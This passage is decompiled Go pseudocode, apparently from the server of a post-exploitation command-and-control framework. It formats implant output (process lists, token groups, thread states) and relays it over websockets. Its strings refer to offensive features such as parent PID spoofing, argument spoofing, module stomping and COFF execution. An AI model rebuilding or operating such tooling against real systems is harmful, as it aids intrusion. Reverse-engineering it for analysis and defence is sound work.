                  v2358 = 0;
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &off_910FD0;
                  v1099 = runtime.convTstring(*(_QWORD *)(v3268._0 + 16LL), *(_QWORD *)(v3268._0 + 24LL));
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v1099;
                  v2785 = fmt.Sprintf("%-20s%s\n", 8, &v2357, 2, 2);
                  v2786 = runtime.concatstring2(0, v2295, v2043, v2785._0, v2785._1);
                  v1091 = (const char *)v2786._0;
                  v1090 = v2786._1;
                }
                else
                {
                  v1090 = v2043;
                  v1091 = v2295;
                }
              }
              else
              {
                v1090 = v2043;
                v1091 = v2295;
              }
            }
            else if ( *(_QWORD *)(v3268._0 + 8LL) == 1 )
            {
              v2318 = v3268._0;
              v1089 = *(_BYTE **)v3268._0;
              if ( **(_BYTE **)v3268._0 == 48 )
              {
                v2782 = strings.Join(v3268._0 + 32LL, v3268._1 - 2LL, v1088 - 2, &unk_910A68, 1);
                str = (uint8 *)v2782._0;
                v2086 = v2782._1;
                v2360 = 0;
                v2361 = 0;
                *(_QWORD *)&v2359 = &RTYPE_string;
                *((_QWORD *)&v2359 + 1) = &off_910FB0;
                v1096 = runtime.convTstring(*(_QWORD *)(v2318 + 16), *(_QWORD *)(v2318 + 24));
                *(_QWORD *)&v2360 = &RTYPE_string;
                *((_QWORD *)&v2360 + 1) = v1096;
                v1097 = runtime.convTstring(str, v2086);
                *(_QWORD *)&v2361 = &RTYPE_string;
                *((_QWORD *)&v2361 + 1) = v1097;
                v2783 = fmt.Sprintf("%-20s%-20s(%s)\n", 15, &v2359, 3, 3);
                v2784 = runtime.concatstring2(0, v2295, v2043, v2783._0, v2783._1);
                v1091 = (const char *)v2784._0;
                v1090 = v2784._1;
              }
              else if ( *v1089 == 50 )
              {
                v2779 = strings.Join(
                          v3268._0 + (((2 - v1088) >> 63) & 0x20uLL),
                          v3268._1 - 2LL,
                          v1088 - 2,
                          &unk_910A68,
                          1);
                str = (uint8 *)v2779._0;
                v2086 = v2779._1;
                v2360 = 0;
                v2361 = 0;
                *(_QWORD *)&v2359 = &RTYPE_string;
                *((_QWORD *)&v2359 + 1) = &sEnabledAdjuste;
                v1094 = runtime.convTstring(*(_QWORD *)(v2318 + 16), *(_QWORD *)(v2318 + 24));
                *(_QWORD *)&v2360 = &RTYPE_string;
                *((_QWORD *)&v2360 + 1) = v1094;
                v1095 = runtime.convTstring(str, v2086);
                *(_QWORD *)&v2361 = &RTYPE_string;
                *((_QWORD *)&v2361 + 1) = v1095;
                v2780 = fmt.Sprintf("%-20s%-20s(%s)\n", 15, &v2359, 3, 3);
                v2781 = runtime.concatstring2(0, v2295, v2043, v2780._0, v2780._1);
                v1091 = (const char *)v2781._0;
                v1090 = v2781._1;
              }
              else if ( *v1089 == 51 )
              {
                v2776 = strings.Join(
                          v3268._0 + (((2 - v1088) >> 63) & 0x20uLL),
                          v3268._1 - 2LL,
                          v1088 - 2,
                          &unk_910A68,
                          1);
                str = (uint8 *)v2776._0;
                v2086 = v2776._1;
                v2360 = 0;
                v2361 = 0;
                *(_QWORD *)&v2359 = &RTYPE_string;
                *((_QWORD *)&v2359 + 1) = &off_910FD0;
                v1092 = runtime.convTstring(*(_QWORD *)(v2318 + 16), *(_QWORD *)(v2318 + 24));
                *(_QWORD *)&v2360 = &RTYPE_string;
                *((_QWORD *)&v2360 + 1) = v1092;
                v1093 = runtime.convTstring(str, v2086);
                *(_QWORD *)&v2361 = &RTYPE_string;
                *((_QWORD *)&v2361 + 1) = v1093;
                v2777 = fmt.Sprintf("%-20s%-20s(%s)\n", 15, &v2359, 3, 3);
                v2778 = runtime.concatstring2(0, v2295, v2043, v2777._0, v2777._1);
                v1091 = (const char *)v2778._0;
                v1090 = v2778._1;
              }
              else
              {
                v1090 = v2043;
                v1091 = v2295;
              }
            }
            else
            {
              v1090 = v2043;
              v1091 = v2295;
            }
            v1064 = v1981 + 1;
            v1065 = v1090;
            v1066 = v1091;
            v1792 = v2107;
            v1793 = v1826;
          }
          *(_QWORD *)&v2359 = &RTYPE_string;
          *((_QWORD *)&v2359 + 1) = &sGroupNames;
          *(_QWORD *)&v2360 = &RTYPE_string;
          *((_QWORD *)&v2360 + 1) = &off_910FF0;
          *(_QWORD *)&v2361 = &RTYPE_string;
          *((_QWORD *)&v2361 + 1) = &sAttributes;
          v2791 = fmt.Sprintf("\n%-60s%-50s%s", 13, &v2359, 3, 3);
          v2792 = runtime.concatstring3(
                    0,
                    v2295,
                    v2043,
                    v2791._0,
                    v2791._1,
                    "\n"
                    "===================================================================================================="
                    "============================\n",
                    130);
          v1744 = (const char *)v2792._0;
          a2 = v2792._1;
          v1102 = v1916 - 2;
          v1991 = v1916 - 2;
          ii = 0;
          while ( ii < v1102 )
          {
            v2295 = v1744;
            v2043 = a2;
            v1980 = ii;
            v3266 = strings.Split(*(_QWORD *)(16 * ii + v2223 + 32), *(_QWORD *)(v2223 + 16 * ii + 40), &unk_84BFBA, 1);
            if ( (__int64)v3266._1 >= 3 )
            {
              v2324 = (_QWORD *)v3266._0;
              v2357 = 0;
              v2358 = 0;
              v1103 = runtime.convTstring(*(_QWORD *)v3266._0, *(_QWORD *)(v3266._0 + 8LL));
              *(_QWORD *)&v2357 = &RTYPE_string;
              *((_QWORD *)&v2357 + 1) = v1103;
              v1104 = runtime.convTstring(v2324[2], v2324[3]);
              *(_QWORD *)&v2358 = &RTYPE_string;
              *((_QWORD *)&v2358 + 1) = v1104;
              v2793 = fmt.Sprintf("%-60s%s", 7, &v2357, 2, 2);
              v1105 = v2324[5];
              if ( v1105 != 0 )
              {
                v1992 = v2793._1;
                v2248 = v2793._0;
                v2794 = strconv.ParseInt(v2324[4], v1105, 16, 64);
                v1769 = v2794._0;
                if ( v2794._1 != 0 )
                {
                  a2 = v2043;
                  v1744 = v2295;
                }
                else
                {
                  v1990 = v2794._0;
                  if ( (v2794._0 & 0x10) != 0 )
                  {
                    v2795 = runtime.concatstring2(0, 0, 0, "Group used for deny only, ", 26);
                    v1106 = v2795._1;
                    v1107 = v2795._0;
                    v1769 = v1990;
                  }
                  else
                  {
                    v1106 = 0;
                    v1107 = 0;
                  }
                  if ( (v1769 & 1) != 0 )
                  {
                    v2796 = runtime.concatstring2(0, v1107, v1106, "Mandatory group, ", 17);
                    v1106 = v2796._1;
                    v1107 = v2796._0;
                    v1769 = v1990;
                  }
                  if ( (v1769 & 2) != 0 )
                  {
                    v2797 = runtime.concatstring2(0, v1107, v1106, "Enabled by default, ", 20);
                    v1106 = v2797._1;
                    v1107 = v2797._0;
                    v1769 = v1990;
                  }
                  if ( (v1769 & 4) != 0 )
                  {
                    v2798 = runtime.concatstring2(0, v1107, v1106, "Enabled group, ", 15);
                    v1106 = v2798._1;
                    v1107 = v2798._0;
                    v1769 = v1990;
                  }
                  if ( (v1769 & 8) != 0 )
                  {
                    v2799 = runtime.concatstring2(0, v1107, v1106, "Group owner", 11);
                    v1106 = v2799._1;
                    v1107 = v2799._0;
                  }
                  v3267 = strings.TrimSuffix(v1107, v1106, &unk_84C011, 2);
                  v2247 = v3267._0;
                  v1989 = v3267._1;
                  v2357 = 0;
                  v2358 = 0;
                  v1108 = runtime.convTstring(v2248, v1992);
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = v1108;
                  v1109 = runtime.convTstring(v2247, v1989);
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v1109;
                  v2800 = fmt.Sprintf("%-110s%s\n", 9, &v2357, 2, 2);
                  v2801 = runtime.concatstring2(0, v2295, v2043, v2800._0, v2800._1);
                  v1744 = (const char *)v2801._0;
                  a2 = v2801._1;
                }
              }
              else
              {
                a2 = v2043;
                v1744 = v2295;
              }
            }
            else
            {
              a2 = v2043;
              v1744 = v2295;
            }
            ii = v1980 + 1;
            v1102 = v1991;
          }
          goto LABEL_1277;
        default:
          goto LABEL_1032;
      }
    }
    if ( ii <= 57502 )
    {
      if ( ii != 55795 )
      {
        if ( ii == 57501 )
        {
          v2373[0] = &RTYPE_string;
          v2373[1] = &off_9115C0;
          v2373[2] = &RTYPE_string;
          v2373[3] = &off_9112B0;
          v2373[4] = &RTYPE_string;
          v2373[5] = &off_9115D0;
          v2373[6] = &RTYPE_string;
          v2373[7] = &sThreadCount;
          v2373[8] = &RTYPE_string;
          v2373[9] = &sDomainUser;
          v2373[10] = &RTYPE_string;
          v2373[11] = &off_911600;
          v2755 = fmt.Sprintf(" %-8s | %-8s | %-6s | %-14s | %-40s | %s", 40, v2373, 6, 6);
          v2756 = runtime.concatstring3(
                    0,
                    "[*] Process list:\n\n",
                    19,
                    v2755._0,
                    v2755._1,
                    "\n"
                    "=========================================================================================================\n",
                    107);
          v1767 = v2756._0;
          v1768 = v2756._1;
          if ( v2398 <= 1 )
          {
            v1034 = 0;
            v1035 = 0;
          }
          else
          {
            v1844 = v2756._1;
            v2123 = v2756._0;
            v3282 = strings.Split(v2396, v2398, unk_90EFF0, 1);
            v1796 = v3282._0;
            v1797 = v3282._1;
            v1902 = v3282._1;
            v2202 = v3282._0;
            v1032 = 0;
            v1033 = 0;
            v1027 = 0;
            while ( v1797 > v1032 )
            {
              v2030 = v1033;
              v2282 = v1027;
              v1969 = v1032;
              v3283 = strings.Split(
                        *(_QWORD *)(16 * v1032 + v1796),
                        *(_QWORD *)(16 * v1032 + v1796 + 8),
                        &unk_90F158,
                        1);
              if ( v3283._1 == 6 )
              {
                v2333 = (_QWORD *)v3283._0;
                memset(v2373, 0, sizeof(v2373));
                v1229 = runtime.convTstring(*(_QWORD *)v3283._0, *(_QWORD *)(v3283._0 + 8LL));
                v2373[0] = &RTYPE_string;
                v2373[1] = v1229;
                v1230 = runtime.convTstring(v2333[2], v2333[3]);
                v2373[2] = &RTYPE_string;
                v2373[3] = v1230;
                v1231 = runtime.convTstring(v2333[4], v2333[5]);
                v2373[4] = &RTYPE_string;
                v2373[5] = v1231;
                v1232 = runtime.convTstring(v2333[6], v2333[7]);
                v2373[6] = &RTYPE_string;
                v2373[7] = v1232;
                v1233 = runtime.convTstring(v2333[8], v2333[9]);
                v2373[8] = &RTYPE_string;
                v2373[9] = v1233;
                v1234 = runtime.convTstring(v2333[10], v2333[11]);
                v2373[10] = &RTYPE_string;
                v2373[11] = v1234;
                v2899 = fmt.Sprintf(" %-8s | %-8s | %-6s | %-14s | %-40s | %s\n", 41, v2373, 6, 6);
                v2900 = runtime.concatstring2(0, v2282, v2030, v2899._0, v2899._1);
                v1228 = v2900._0;
                v1227 = v2900._1;
              }
              else
              {
                v1227 = v2030;
                v1228 = v2282;
              }
              v1032 = v1969 + 1;
              v1033 = v1227;
              v1027 = v1228;
              v1796 = v2202;
              v1797 = v1902;
            }
            v1767 = v2123;
            v1768 = v1844;
            v1034 = v1033;
            v1035 = v1027;
          }
          if ( v1034 <= 1 )
          {
            v2354._0 = "ignore";
            v2354._1 = 6;
            runtime.deferreturn((unsigned int)"ignore", v1768, v1034, v1026, v1027, v1028, v1029, v1030, v1031);
          }
          else
          {
            v2354 = runtime.concatstring2(0, v1767, v1768, v1035, v1034);
            runtime.deferreturn(v2354._0, v2354._1, v1220, v1221, v1222, v1223, v1224, v1225, v1226);
          }
          result._1 = v2354._1;
          result._0 = v2354._0;
        }
        else
        {
          if ( ii != 57502 )
            goto LABEL_1032;
          if ( a7 == 0 )
            goto LABEL_1046;
          `sync.(*Mutex).Lock`(&stru_B898E8);
          v3284 = strings.Split(v2396, v2398, unk_90EFF0, 1);
          if ( v3284._1 == 0 )
            runtime.panicIndex(0, 0, 0);
          v2129 = *(_QWORD *)v3284._0;
          v1849 = *(_QWORD *)(v3284._0 + 8LL);
          memset(v2372, 0, sizeof(v2372));
          runtime.mapiterinit(&`RTYPE_map[string]map[string]*github.com/gorilla/websocket.Conn`, qword_B590D0, v2372);
          while ( 1 )
          {
            if ( v2372[0] == 0 )
            {
LABEL_1424:
              `sync.(*Mutex).Unlock`(&stru_B898E8);
              goto LABEL_1046;
            }
            v1235 = *(_QWORD *)(v2372[0] + 8LL);
            if ( v1235 == v1849 )
            {
              v2335 = *(_QWORD *)v2372[1];
              if ( (unsigned __int8)runtime.memequal(*(_QWORD *)v2372[0], v2129, v1235) != 0
                && runtime.mapaccess2_faststr(
                     &`RTYPE_map[string]*github.com/gorilla/websocket.Conn`,
                     v2335,
                     v2392,
                     v2394)._1 != 0 )
              {
                v3285 = strings.Split(v2396, v2398, unk_90EFF0, 1);
                if ( v3285._1 == 0 )
                  runtime.panicSliceB(1, 0);
                strings.Join((((1 - v1236) >> 63) & 0x10) + v3285._0, v3285._1 - 1LL, v1236 - 1, unk_90EFF0, 1);
                v3449 = runtime.stringtoslicebyte(0);
                v2349 = v3449._0;
                v2086 = v3449._1;
                len = v3449._2;
                v1237 = (_QWORD *)runtime.mapaccess1_faststr(
                                    &`RTYPE_map[string]*github.com/gorilla/websocket.Conn`,
                                    v2335,
                                    v2392,
                                    v2394);
                v1238 = `github.com/gorilla/websocket.(*Conn).WriteMessage`(*v1237, 1, v2349, v2086, len);
                if ( v1238 != 0 )
                  break;
              }
            }
            runtime.mapiternext(v2372);
          }
          v2049 = v1238;
          v2304 = v1239;
          `sync.(*Mutex).Unlock`(&stru_B898E8);
          v3286 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v2049 + 24))(v2304);
          v2901 = runtime.concatstring2(0, "Process Explorer connection dropped: ", 37, v3286._0, v3286._1);
          v2086 = v2901._1;
          str = (uint8 *)v2901._0;
          v2411 = (`struct { F uintptr; .autotmp_602 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_602 string }`);
          v2411->.F = (uintptr)main.process_badger_output.func15;
          v2411->.autotmp_602.len = v2086;
          if ( dword_B89DB0 != 0 )
          {
            v1241 = runtime.gcWriteBarrier1();
            v1240 = str;
            *v1241 = str;
          }
          else
          {
            v1240 = str;
          }
          v2411->.autotmp_602.str = v1240;
          runtime.newproc(v2411);
          v1242 = (`*github.com/gorilla/websocket.Conn` *)runtime.mapaccess1_faststr(
                                                            &`RTYPE_map[string]*github.com/gorilla/websocket.Conn`,
                                                            v2335,
                                                            v2392,
                                                            v2394);
          v2902 = `github.com/gorilla/websocket.(*Conn).Close`(*v1242);
          v2354._0 = "ignore";
          v2354._1 = 6;
          runtime.deferreturn(v2902.tab, v2902.data, (unsigned int)"ignore", v1243, v1244, v1245, v1246, v1247, v1248);
          result._1 = v2354._1;
          result._0 = v2354._0;
        }
        return result;
      }
      if ( a7 != 1 || *(_BYTE *)a6 != 63 )
        goto LABEL_1046;
      goto LABEL_1137;
    }
    switch ( ii )
    {
      case 58097LL:
        if ( a7 <= 1 )
          goto LABEL_1046;
        v3274 = strings.Split(a6, a7, unk_90EFF0, 1);
        LODWORD(a2) = v3274._1;
        if ( v3274._1 == 0 )
          goto LABEL_1046;
        v2757 = strconv.Atoi(*(_QWORD *)v3274._0, *(_QWORD *)(v3274._0 + 8LL));
        LODWORD(a2) = v2757._1;
        if ( v2757._1 == 0 )
        {
          switch ( v2757._0 )
          {
            case 1LL:
              v2354._0 = "[*] Cleared imported powershell module";
              v2354._1 = 38;
              runtime.deferreturn(
                (unsigned int)"[*] Cleared imported powershell module",
                0,
                (unsigned int)jpt_755A20,
                a4,
                (_DWORD)k,
                a6,
                a7,
                (_DWORD)a8,
                a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              break;
            case 2LL:
              v2354._0 = "[*] Parent PID spoofing cleared";
              v2354._1 = 31;
              runtime.deferreturn(
                (unsigned int)"[*] Parent PID spoofing cleared",
                0,
                (unsigned int)jpt_755A20,
                a4,
                (_DWORD)k,
                a6,
                a7,
                (_DWORD)a8,
                a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              break;
            case 3LL:
              v2354._0 = "[*] Child process for fork and run is not configured";
              v2354._1 = 52;
              runtime.deferreturn(
                (unsigned int)"[*] Child process for fork and run is not configured",
                0,
                (unsigned int)jpt_755A20,
                a4,
                (_DWORD)k,
                a6,
                a7,
                (_DWORD)a8,
                a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              break;
            case 4LL:
              v2354._0 = "[*] Spoofed arguments for process creation cleared";
              v2354._1 = 50;
              runtime.deferreturn(
                (unsigned int)"[*] Spoofed arguments for process creation cleared",
                0,
                (unsigned int)jpt_755A20,
                a4,
                (_DWORD)k,
                a6,
                a7,
                (_DWORD)a8,
                a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              break;
            case 5LL:
              v2354._0 = "[*] Dll blocking disabled";
              v2354._1 = 25;
              runtime.deferreturn(
                (unsigned int)"[*] Dll blocking disabled",
                0,
                (unsigned int)jpt_755A20,
                a4,
                (_DWORD)k,
                a6,
                a7,
                (_DWORD)a8,
                a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              break;
            case 6LL:
              v2354._0 = "[*] WMI config cleared";
              v2354._1 = 22;
              runtime.deferreturn(
                (unsigned int)"[*] WMI config cleared",
                0,
                (unsigned int)jpt_755A20,
                a4,
                (_DWORD)k,
                a6,
                a7,
                (_DWORD)a8,
                a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              break;
            case 7LL:
              v2354._0 = "[*] vault cleared";
              v2354._1 = 17;
              runtime.deferreturn(
                (unsigned int)"[*] vault cleared",
                0,
                (unsigned int)jpt_755A20,
                a4,
                (_DWORD)k,
                a6,
                a7,
                (_DWORD)a8,
                a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              break;
            case 8LL:
              v2354._0 = "[*] Control Flow Guard reset for new processes (enabled)";
              v2354._1 = 56;
              runtime.deferreturn(
                (unsigned int)"[*] Control Flow Guard reset for new processes (enabled)",
                0,
                (unsigned int)jpt_755A20,
                a4,
                (_DWORD)k,
                a6,
                a7,
                (_DWORD)a8,
                a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              break;
            case 9LL:
              v2354._0 = "[*] COFF arguments cleared";
              v2354._1 = 26;
              runtime.deferreturn(
                (unsigned int)"[*] COFF arguments cleared",
                0,
                (unsigned int)jpt_755A20,
                a4,
                (_DWORD)k,
                a6,
                a7,
                (_DWORD)a8,
                a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              break;
            case 0xALL:
              v2354._0 = "[*] Module stomping cleared for 'coffexec/memexec'";
              v2354._1 = 50;
              runtime.deferreturn(
                (unsigned int)"[*] Module stomping cleared for 'coffexec/memexec'",
                0,
                (unsigned int)jpt_755A20,
                a4,
                (_DWORD)k,
                a6,
                a7,
                (_DWORD)a8,
                a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              break;
            case 0xBLL:
              v2354._0 = "[*] WinRM config cleared";
              v2354._1 = 24;
              runtime.deferreturn(
                (unsigned int)"[*] WinRM config cleared",
                0,
                (unsigned int)jpt_755A20,
                a4,
                (_DWORD)k,
                a6,
                a7,
                (_DWORD)a8,
                a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              break;
            default:
              goto LABEL_1046;
          }
          return result;
        }
        goto LABEL_1164;
      case 58573LL:
        if ( a7 <= 1 )
          goto LABEL_1046;
        v3275 = strings.Split(a6, a7, unk_90EFF0, 1);
        cap = v3275._0;
        a2 = v3275._1;
        v1881 = v3275._1;
        v2173 = v3275._0;
        ii = 0;
        v17 = 24;
        k = "[*] Thread Enumeration:\n";
LABEL_1284:
        if ( a2 <= ii )
          goto LABEL_1859;
        v2010 = v17;
        v2262 = k;
        v1954 = ii;
        v3276 = strings.Split(*(_QWORD *)(16 * ii + cap), *(_QWORD *)(16 * ii + cap + 8), &unk_84BFBA, 1);
        if ( v3276._1 == 0 )
          runtime.panicIndex(0, 0, 0);
        v2066 = v3276._1;
        v2067 = v1117;
        v2320 = v3276._0;
        v3277 = strings.Split(*(_QWORD *)v3276._0, *(_QWORD *)(v3276._0 + 8LL), &unk_910A68, 1);
        if ( (__int64)v3277._1 < 2 )
        {
          v1118 = v2010;
          v1119 = v2262;
          goto LABEL_1283;
        }
        v2110 = v3277._0;
        v2357 = 0;
        v2358 = 0;
        v1120 = runtime.convTstring(*(_QWORD *)v3277._0, *(_QWORD *)(v3277._0 + 8LL));
        *(_QWORD *)&v2357 = &RTYPE_string;
        *((_QWORD *)&v2357 + 1) = v1120;
        v1121 = runtime.convTstring(*(_QWORD *)(v2110 + 16), *(_QWORD *)(v2110 + 24));
        *(_QWORD *)&v2358 = &RTYPE_string;
        *((_QWORD *)&v2358 + 1) = v1121;
        v2806 = fmt.Sprintf("\n[+] Process ID: %s | Process Name: %s", 38, &v2357, 2, 2);
        v2807 = runtime.concatstring2(
                  0,
                  v2806._0,
                  v2806._1,
                  "\n====================================================\n",
                  54);
        v2118 = v2807._0;
        v1839 = v2807._1;
        *(_QWORD *)&v2359 = &RTYPE_string;
        *((_QWORD *)&v2359 + 1) = &off_911B30;
        *(_QWORD *)&v2360 = &RTYPE_string;
        *((_QWORD *)&v2360 + 1) = &sStartAddress;
        *(_QWORD *)&v2361 = &RTYPE_string;
        *((_QWORD *)&v2361 + 1) = &off_9112A0;
        v2808 = fmt.Sprintf("%-10s|%-20s|%s", 14, &v2359, 3, 3);
        v2809 = runtime.concatstring3(
                  0,
                  v2118,
                  v1839,
                  v2808._0,
                  v2808._1,
                  "\n====================================================\n",
                  54);
        v1770 = v2809._0;
        v1771 = v2809._1;
        v2118 = v2809._0;
        v1839 = v2809._1;
        v1122 = v2320 + (((1 - v2067) >> 63) & 0x10);
        v2320 = v1122;
        v1123 = --v2066;
        v1124 = 0;
        a4 = 0;
        a6 = 0;
        while ( 1 )
        {
          if ( v1124 >= v1123 )
          {
            if ( a4 > 1 )
            {
              v2810 = runtime.concatstring3(0, v2262, v2010, v1770, v1771, a6, a4);
              v1119 = (const char *)v2810._0;
              v1118 = v2810._1;
            }
            else
            {
              v1118 = v2010;
              v1119 = v2262;
            }
LABEL_1283:
            ii = v1954 + 1;
            v17 = v1118;
            k = v1119;
            cap = v2173;
            a2 = v1881;
            goto LABEL_1284;
          }
          v2126 = a6;
          v1847 = a4;
          v1943 = v1124;
          v2086 = 16 * v1124;
          if ( (__int64)strings.Split(
                          *(_QWORD *)(16 * v1124 + v1122),
                          *(_QWORD *)(16 * v1124 + v1122 + 8),
                          &unk_910A68,
                          1)._1 < 3 )
          {
            v1125 = v1847;
            v1126 = v2126;
            goto LABEL_1293;
          }
          v3278 = strings.Split(*(_QWORD *)(v2086 + v2320), *(_QWORD *)(v2086 + v2320 + 8), &unk_910A68, 1);
          if ( v3278._1 == 0 )
            runtime.panicIndex(0, 0, 0);
          v1127 = *(_QWORD *)(v2086 + v2320);
          v1128 = *(_QWORD *)(v2086 + v2320 + 8);
          v2319 = *(_QWORD *)v3278._0;
          v2065 = *(_QWORD *)(v3278._0 + 8LL);
          v3279 = strings.Split(v1127, v1128, &unk_910A68, 1);
          if ( v3279._1 <= 1u )
            runtime.panicIndex(1, v3279._1, v3279._1);
          v1129 = *(_QWORD *)(v2086 + v2320);
          v1130 = *(_QWORD *)(v2086 + v2320 + 8);
          v2317 = *(_QWORD *)(v3279._0 + 16LL);
          v2064 = *(_QWORD *)(v3279._0 + 24LL);
          v3280 = strings.Split(v1129, v1130, &unk_910A68, 1);
          if ( v3280._1 <= 2u )
            runtime.panicIndex(2, v3280._1, v3280._1);
          if ( *(_QWORD *)(v3280._0 + 40LL) == 1 )
          {
            a8 = *(_BYTE **)(v3280._0 + 32LL);
            if ( *a8 == 50 )
            {
              v2359 = 0;
              v2360 = 0;
              v2361 = 0;
              v1218 = runtime.convTstring(v2319, v2065);
              *(_QWORD *)&v2359 = &RTYPE_string;
              *((_QWORD *)&v2359 + 1) = v1218;
              v1219 = runtime.convTstring(v2317, v2064);
              *(_QWORD *)&v2360 = &RTYPE_string;
              *((_QWORD *)&v2360 + 1) = v1219;
              *(_QWORD *)&v2361 = &RTYPE_string;
              *((_QWORD *)&v2361 + 1) = &off_911B50;
              v2897 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
              v2898 = runtime.concatstring2(0, v2126, v1847, v2897._0, v2897._1);
              v1126 = v2898._0;
              v1125 = v2898._1;
            }
            else
            {
              if ( *a8 != 53 )
              {
                v1125 = v1847;
                v1126 = v2126;
                goto LABEL_1293;
              }
              v3281 = strings.Split(*(_QWORD *)(v2086 + v2320), *(_QWORD *)(v2086 + v2320 + 8), &unk_910A68, 1);
              if ( v3281._1 <= 3u )
                runtime.panicIndex(3, v3281._1, v3281._1);
              v1131 = *(_QWORD *)(v3281._0 + 56LL);
              a8 = *(_BYTE **)(v3281._0 + 48LL);
              if ( v1131 == 1 )
              {
                switch ( *a8 )
                {
                  case '0':
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1150 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1150;
                    v1151 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1151;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitExecutive;
                    v2829 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2830 = runtime.concatstring2(0, v2126, v1847, v2829._0, v2829._1);
                    v1126 = v2830._0;
                    v1125 = v2830._1;
                    goto LABEL_1293;
                  case '1':
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1148 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1148;
                    v1149 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1149;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitFreepage;
                    v2827 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2828 = runtime.concatstring2(0, v2126, v1847, v2827._0, v2827._1);
                    v1126 = v2828._0;
                    v1125 = v2828._1;
                    goto LABEL_1293;
                  case '2':
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1146 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1146;
                    v1147 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1147;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitPagein;
                    v2825 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2826 = runtime.concatstring2(0, v2126, v1847, v2825._0, v2825._1);
                    v1126 = v2826._0;
                    v1125 = v2826._1;
                    goto LABEL_1293;
                  case '3':
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1144 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1144;
                    v1145 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1145;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitPoolalloca;
                    v2823 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2824 = runtime.concatstring2(0, v2126, v1847, v2823._0, v2823._1);
                    v1126 = v2824._0;
                    v1125 = v2824._1;
                    goto LABEL_1293;
                  case '4':
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1142 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1142;
                    v1143 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1143;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitDelayexecu;
                    v2821 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2822 = runtime.concatstring2(0, v2126, v1847, v2821._0, v2821._1);
                    v1126 = v2822._0;
                    v1125 = v2822._1;
                    goto LABEL_1293;
                  case '5':
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1140 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1140;
                    v1141 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1141;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitSuspended;
                    v2819 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2820 = runtime.concatstring2(0, v2126, v1847, v2819._0, v2819._1);
                    v1126 = v2820._0;
                    v1125 = v2820._1;
                    goto LABEL_1293;
                  case '6':
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1138 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1138;
                    v1139 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1139;
